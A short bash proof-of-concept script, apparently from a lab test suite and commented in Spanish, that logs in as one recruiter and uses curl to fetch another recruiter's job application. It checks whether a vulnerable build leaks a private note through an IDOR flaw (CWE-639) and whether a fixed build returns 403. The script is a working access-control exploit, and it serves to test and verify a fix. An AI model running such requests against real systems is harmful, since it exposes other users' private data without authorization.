#!/usr/bin/env bash
# V09 - IDOR (CWE-639). dana (r1) lee la postulacion a3 de omar (r2).
POC_ID=V09; source "$(dirname "$0")/lib.sh"
TOK="$(login_token "$BASE" dana@lab.local dana-password-123)"
OTHER="$(curl -s "$BASE/api/applications/a3" -H "Authorization: Bearer $TOK")"
OWN="$(curl -s "$BASE/api/applications/a1" -H "Authorization: Bearer $TOK")"
record "GET /api/applications/a3 (de otro recruiter) como dana" "$OTHER"
record "GET /api/applications/a1 (propia) como dana" "$OWN"
if [ "$TARGET" = vulnerable ]; then
  echo "$OTHER" | grep -q "NOTA PRIVADA de Omar" && pass "acceso a la postulacion de otro recruiter (IDOR)" || fail "no hubo IDOR"
else
  echo "$OTHER" | grep -q "NOTA PRIVADA de Omar" && fail "aun hay IDOR"
  echo "$OTHER" | grep -q "Forbidden" && echo "$OWN" | grep -q '"id":"a1"' && pass "acceso ajeno bloqueado (403) y acceso propio OK" || fail "fallo el control de propiedad"
fi
